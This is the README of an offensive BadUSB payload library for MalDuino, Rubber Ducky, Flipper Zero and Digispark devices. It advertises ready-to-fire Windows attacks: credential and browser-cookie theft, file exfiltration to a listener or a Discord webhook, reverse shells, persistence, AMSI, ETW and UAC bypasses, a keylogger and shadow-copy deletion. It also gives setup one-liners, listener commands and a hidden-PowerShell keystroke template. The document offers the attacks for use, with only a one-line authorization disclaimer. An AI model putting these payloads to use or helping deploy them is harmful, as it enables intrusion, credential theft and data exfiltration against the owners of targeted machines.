<div align="center">

# 🔌 BadUSB Arsenal

**195 scripted attacks. 12 categories. Zero dependencies. One keystroke.**

A curated, syntax-verified payload library for MalDuino, Rubber Ducky, Flipper Zero, and Digispark.
Every payload runs on **stock Windows binaries** — no compiled droppers, no Python, no `pip install`,
no setup on the target box. Plug in, fire, done.

Exfil runs either to your own listener **or straight to a Discord webhook** — no VPS, no port
forwarding, nothing to host. Every exfil payload ships in both flavours.

[![Payloads](https://img.shields.io/badge/payloads-195-black?style=flat-square)](payloads/00_INDEX.txt)
[![Sinks](https://img.shields.io/badge/sinks-http%20%7C%20discord-blueviolet?style=flat-square)](#-two-exfil-backends--pick-one)
[![Categories](https://img.shields.io/badge/categories-12-black?style=flat-square)](#-category-map)
[![Verified](https://img.shields.io/badge/syntax-125%2F125%20pass-brightgreen?style=flat-square)](#-quality-gates)
[![Live tested](https://img.shields.io/badge/host%20executed-25%2F25-brightgreen?style=flat-square)](#-quality-gates)
[![Device](https://img.shields.io/badge/MalDuino-%3C1.5KB-red?style=flat-square)](#-device-compatibility)
[![License](https://img.shields.io/badge/license-MIT-blue?style=flat-square)](LICENSE)

</div>

---

Most BadUSB repos give you a reverse shell, a wallpaper prank, and a folder of dead scripts that
break on the first Windows 11 build with a new line buffer. This one is different: every
`STRING` line is capped at 95 characters so duckduino's ~128-byte buffer never truncates a command,
every PowerShell payload was parsed by the real PowerShell parser, and a quarter of the library was
**actually executed on a live host** with a listener attached to confirm the bytes land.

## 📋 Table of Contents

- [Quick Start](#-quick-start)
- [Category Map](#-category-map)
- [Quality Gates](#-quality-gates)
- [Device Compatibility](#-device-compatibility)
- [Two Exfil Backends](#-two-exfil-backends--pick-one)
- [What Was Fixed During Testing](#-what-was-fixed-during-testing)
- [Payload Anatomy](#-payload-anatomy)
- [Regenerating the Library](#-regenerating-the-library)
- [Known Limits](#-known-limits)
- [Legal](#-legal)

## 🚀 Quick Start

```bash
git clone https://github.com/ZafranYusof/badusb-arsenal.git
cd badusb-arsenal
```

1. Pick payloads from [`payloads/00_INDEX.txt`](payloads/00_INDEX.txt).
2. Replace two tokens in the file:
   - `#IP#` → your listener IP
   - `#PORT#` → your listener port
3. Set the encoder to **US keyboard layout**. Non-US layouts mistype `@ / \ ' " [ ] { }`.
4. Drop the `.txt` on the device and fire.

> `payloads/` keeps `#IP#` / `#PORT#` as tokens so the library stays reusable.
> Use the one-liner below to stamp your values across a working copy:

```bash
grep -rl '#IP#' payloads | xargs sed -i 's/#IP#/192.168.1.100/g; s/#PORT#/8080/g'
```

Start the matching listener:

```bash
python payloads/server_upload.py 8080     # exfil sink -> uploads/
ncat -lvnp 8080                           # for the reverse shells
```

## 🗂 Category Map

| # | Category | Count | What it does |
|:-:|---|:-:|---|
| 01 | **[Recon](payloads/01_Recon/)** | 9 | Host fingerprint, installed software, network map, domain trust, USB history, recent files |
| 02 | **[Credential](payloads/02_Credential/)** | 12 | Browser stores, session cookies, SSH/GPG keys, cloud CLI tokens, SAM hashes, DPAPI keys, BitLocker |
| 03 | **[Exfil](payloads/03_Exfil/)** | 12 | Documents, Desktop, screenshots, code repos, Outlook PST, OneDrive manifest |
| 04 | **[Execution](payloads/04_Execution/)** | 13 | IEX cradles, certutil, regsvr32 squiblydoo, mshta, in-memory shellcode, BITS, curl |
| 05 | **[Persistence](payloads/05_Persistence/)** | 16 | Run keys, scheduled tasks, WMI subscriptions, Winlogon, COM hijack, IFEO, AppInit, ADS |
| 06 | **[Network](payloads/06_Network/)** | 14 | Reverse/bind shell, RDP enablement, port proxy, VPN dial-back, DNS hijack, hosts poisoning |
| 07 | **[Evasion](payloads/07_Evasion/)** | 18 | Defender exclusions, AMSI reflection + memory patch, ETW patch, five UAC bypasses, log wipe |
| 08 | **[Lateral](payloads/08_Lateral/)** | 12 | PsExec, `wmic /node`, WinRM, PSSession, remote `sc`, `net use` |
| 09 | **[Impact](payloads/09_Impact/)** | 15 | Wallpaper takeover, shadow copy deletion, internet blackout, Defender disabled, forced reboot |
| 10 | **[Social](payloads/10_Social/)** | 13 | Fake credential prompt, native toast, TTS, fake "do not power off" progress bar |
| 11 | **[Input](payloads/11_Input/)** | 8 | True `WH_KEYBOARD_LL` keylogger (not polling), clipboard logger, click-screenshot, UI Automation grab |
| 12 | **[Bonus](payloads/12_Bonus/)** | 11 | Profile hijack, global git hook, VS Code folderOpen task, mutex guard, self-cleanup |

Every category also carries `_discord` variants — 29 of them total.

Higher numbers land further from recon. If you only read one file, read
[`00_INDEX.txt`](payloads/00_INDEX.txt) — descriptions and caveats for all 153.

## ✅ Quality Gates

| Gate | Method | Result |
|---|---|:-:|
| PowerShell syntax | Every payload passed through `[System.Management.Automation.Language.Parser]::ParseInput` | **125 / 125** |
| Live host execution | 25 safe payloads run against a real listener on a live Win11 box | **25 / 25**, 18 files landed (15 MB) |
| Line length | Max `STRING` length measured across all 153 files | **95 chars** (buffer is ~128 B) |
| Encoding | All files written CRLF, `.txt` | **153 / 153** |
| Comments | `REM` stripped for duckduino builds | **0 present** |
| Quote balance | Command-path payloads checked for unbalanced quotes | **0 defects** |

Blanket "runs on Windows" claims are cheap. The live pass is what makes the difference — it caught
eight real bugs that clean syntax hid.

## 📟 Device Compatibility

| Device | Ready | Notes |
|---|:-:|---|
| MalDuino W / Lite | ✅ | Native target. Split at 95 chars for the duckduino buffer; `DEFAULTDELAY 20` jitter on top. |
| Rubber Ducky | ✅ | Raise `DEFAULTDELAY` to `40` on slow hosts. |
| Flipper Zero | ⚠️ | Works, but inline ducky syntax differs. Prefer the `.txt` → BadUSB converter. |
| Digispark | ⚠️ | Tight flash budget — trim recon and exfil payloads. |

Every file stays **under 1.5 KB** to fit the MalDuino W's 32 KB flash with room to spare.

## 🌐 Two Exfil Backends — Pick One

Every exfil payload ships in **two flavours**. The transfer helper (`UD`) reads a `SINK` token, so
the same script works either way:

| Flavour | `SINK` | Needs a server? | Use when |
|---|:-:|:-:|---|
| `name.txt` | `http` | Yes — `server_upload.py` | Same LAN, full control, unlimited size |
| `name_discord.txt` | `discord` | **No** | Off-network, VPS-free, phone-only handling |

**Discord mode** posts a proper `multipart/form-data` body with the file under field `files[0]`
straight to your webhook. Nothing to host, nothing to port-forward — the box only needs outbound
HTTPS, which it already has. Files land in the channel as attachments.

Set `#WEBHOOK#` once and every `_discord` payload is ready:

```bash
grep -rl '#WEBHOOK#' payloads | xargs -i{} sed -i 's|#WEBHOOK#|https://discord.com/api/webhooks/ID/TOKEN|' {}
```

Tested end to end: a 6,175-byte credential dump posted and returned HTTP 200 with a valid
attachment ID.

**Trade-offs, honestly:** Discord caps a single upload at 10 MB (25 MB on boosted servers), so
`minus_desktop_mirror` and `desktop_snapshot` will truncate in Discord mode — keep them on `http`.
Discord also rate-limits roughly 5 requests per 10 s per webhook; batch archives, don't spam
per-file.

**Server mode** — `WebClient.UploadFile` to `http://#IP#:#PORT#/up`.
`payloads/server_upload.py` accepts `GET` (serves staged scripts) and `POST` (saves to `uploads/`),
threaded, no dependencies.

**Shells** — raw TCP, always direct. Send a pairing listener:

```bash
ncat -lvnp 8080
```

The persistent variant re-dials every 30 s, so a dropped connection costs you nothing but time.
Everything else is a one-shot uplink that `try/catch`es and exits clean.

## 🔧 What Was Fixed During Testing

The interesting part — all eight were discovered by running the payloads, not reading them.

| Bug | Symptom | Fix |
|---|---|---|
| `[Drawing.Bitmaps.Screen]` | Screenshots died on `Unable to find type` | Renamed to `[Windows.Forms.Screen]` |
| Trailing `;` before `\|Out-File` | `An empty pipe element is not allowed` | Separator removed |
| `Compress-Archive ($dir+'\*') $env:TEMP+'\x.zip'` | Path parsed as a list, archive never built (11 payloads) | Explicit `-Path` / `-DestinationPath` |
| Single-line here-string `@'…'@` | `No characters are allowed after a here-string header` | Here-strings dropped for `-MemberDefinition` |
| Open Office `~$` lock files | `Compress-Archive` aborts mid-run | `-notlike '~$*'` filter on every collector |
| Whole-profile enumeration | `documents` took **269 s** | Scoped to Desktop/Documents/Downloads → **3 s** |
| `Remove-Item` on an empty list | `Object reference not set to an instance` | `Get-ChildItem … \| Remove-Item` |
| Placeholder exfil path | `UploadFile` threw on a missing file | Defaults to a Desktop path that exists |

`Compress-Archive` choking on a lock file is the nastiest one: the archive builds 95% and then
silently ships nothing. Without a live run you would never see it.

## 🧬 Payload Anatomy

```text
DEFAULTDELAY 20          # per-key jitter, stops dropped characters on slow hosts
DELAY 1800               # let the shell finish drawing
GUI r
DELAY 700
STRING powershell -w hidden -nop -ep bypass -c "..."   # <= 95 chars per line
ENTER
DELAY 2500               # UAC dialog needs time to paint
ALT y
```

Admin-only payloads carry the `DELAY 2500` + `ALT y` tail. That only helps when the account is
already admin — a standard user gets a prompt and nothing else.

## 🛠 Regenerating the Library

Every file is generated, not hand-written:

```bash
python payloads/gen_payloads.py
```

Two builders do the work — `ps()` for the PowerShell path, `cmdp()` for native commands. Add an
`add(CATEGORY, "name", "description", body())` line and rerun. The generator enforces the wrap
limit, CRLF, and the `DEFAULTDELAY` header, so a new payload cannot ship broken formatting.

## 📄 Output Format — What You Get Back

Every payload writes **readable text** first and only zips binaries when it has to. No delimiter
guesswork, no hex dumps you have to decode by hand.

| Category | Output |
| --- | --- |
| `01_Recon` | Plain `KEY: value` lines, one finding per line |
| `02_Credential` | Targets, usernames, plaintext blobs, base64 for `CredEnumerate` hits, decrypted-later blobs |
| `03_Exfil` | `manifest.txt` listing every collected path, then the bundle |
| `06_Network` | Interface/route/Wi-Fi profile tables rendered with `Format-List` |
| `12_Bonus` | Config written in the format the target tool actually reads |

Zip-only payloads that used to arrive blind now ship a `manifest.txt` inside, and when nothing is
found they send a `_none.txt` note instead of silence. Ambiguous "did it run?" runs are gone.

## ⚠️ Known Limits

- **Chromium 127+ credentials.** Blobs are `v20`-prefixed (App-Bound Encryption). The collected
  `Login Data` and `Local State` are still useful, but decryption needs the DPAPI master key from the
  same machine — the payloads collect it, a plain offline crack will not open it.
- **Keylogger fidelity.** `11_Input/keylogger_cs.txt` uses a real `WH_KEYBOARD_LL` hook with a message
  pump, so it is not guesswork like a `GetAsyncKeyState` poll. Still, output is a raw character
  stream — expect `Shift`-less capitals.
- **Admin payloads.** UAC bypasses only move an already-admin token to high integrity. From a
  standard user they fail silently.
- **`lsass_minidump_ps` / `ntlm_hash_dump`.** Admin required; some AV configurations interrupt the
  handle.
- **`run_buffer_shellcode`.** Ships a placeholder — paste your own base64.
- **Loop payloads.** Screenshot and clipboard loops carry a hard iteration cap so they stop on their
  own instead of running until reboot.

## ⚖️ Legal

MIT licensed. Use it on machines you own or are authorised to test.

<div align="center">

**Built and executed on real hardware — not just written.**

⭐ Star it if a payload here saved you an evening.

</div>
